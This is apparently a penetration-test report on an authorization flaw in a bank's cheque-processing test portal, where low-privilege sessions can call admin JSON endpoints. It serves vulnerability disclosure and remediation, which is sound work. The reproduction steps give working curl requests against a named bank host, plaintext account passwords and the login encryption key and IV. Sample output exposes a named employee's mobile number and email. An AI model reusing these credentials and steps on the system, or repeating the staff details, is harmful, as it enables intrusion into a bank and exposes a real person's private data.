# CAND-02 — BFLA Read: Masters JSON Endpoints Expose Staff PII & Role Config

## Summary
**CVSS 3.1: 7.4 (High)** — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N`
- Attack vector: Network (authenticated API)
- Attack complexity: Low
- Privileges required: Low (valid Maker/Report session)
- User interaction: None
- Scope: Unchanged
- Confidentiality: High (staff PII: codes, names, mobiles, emails; full role/menu/amount config)
- Integrity: Low (role config enumeration enables privilege escalation chaining)
- Availability: None

---

## Steps to Reproduce
**Prerequisites:** Valid low-privilege account (e.g., Maker `C57708` / `shubH@221133` or Report `C54369` / `ModiModi@007`)

**Step 1 — Login and extract anti-forgery token:**
```bash
curl -k -X GET "https://ctsuat.rbl.bank.in:9443/chequeprocessing/" \
  -c cookies.txt
# Parse __RequestVerificationToken, hdn1, hdn2 from response
```

**Step 2 — Encrypt password and login:**
```bash
# AES-128-CBC with key=base64(chaquetrck@123456), iv=base64(rbl@123412341234)
# Use cp_login.py to encrypt password and POST to /
```

**Step 3 — Extract dashboard token and stamp Masters page:**
```bash
curl -k -X GET "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Inward/Inward/Dashboard" \
  -b cookies.txt \
  -H "Accept: text/html"
# Extract __RequestVerificationToken from response

# Stamp any Masters page (required for nav-stamp flow)
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/SetNavigationStamp" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "menuUrl=~/Masters/Master/UserMaster"
```

**Step 4 — Call admin JSON endpoint as low-priv role:**
```bash
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/GetUserById" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "userId=1"
```

**Expected (vulnerable):** HTTP 200 with staff PII:
```json
{
  "success": true,
  "userCode": "52041",
  "userName": "Haresh Narang",
  "mobileNo": "9325129512",
  "emailId": "haresh.narang@rblbank.com",
  "roleId": 1,
  "status": "A"
}
```

**Fixed behavior:** HTTP 403 or empty response — server checks caller has admin role before returning data.

---

## Proof of Impact
- **Staff PII disclosure:** 146 users enumerable via `userId=1..146` (codes, names, mobiles, emails)
- **Full RBAC config exposure:** role trees, menu mappings, amount ranges
- **Finacle retrigger history leak:** 6 retrigger records to Report role (no UI access)
- **Chaining enabler:** CAND-05 (privilege escalation via SaveUserRoles)

Sample response (GetUserById userId=1):
```json
{
  "success": true,
  "userCode": "52041",
  "userName": "Haresh Narang",
  "mobileNo": "9325129512",
  "emailId": "haresh.narang@rblbank.com",
  "roleId": 1,
  "status": "A"
}
```

---

## Impact
- **Portfolio enumeration:** 146 staff records with PII
- **Reconnaissance enabler:** Maps internal user directory for social engineering
- **Chaining:** CAND-03 (write BFLA) → CAND-05 (privilege escalation)
- **Compliance:** PII exposure under banking regulations

---

## Remediation
1. Add `[Authorize(Roles = "Administrator")]` to all `/Masters/Master/*` action methods
2. Implement middleware/attribute for function-level authorization on all AJAX endpoints
3. Apply principle of least privilege: JSON endpoints should enforce same RBAC as their parent pages
4. Return generic error messages (no Oracle constraint names)

---

## References
- Validation record: `state/validations/CAND-02.json`
- Related: CAND-03 (write BFLA), CAND-05 (privilege escalation)
- Evidence: `recon/wo_maker.txt`, `wo_report.txt`, `leak_C54369_SearchTechnical.html`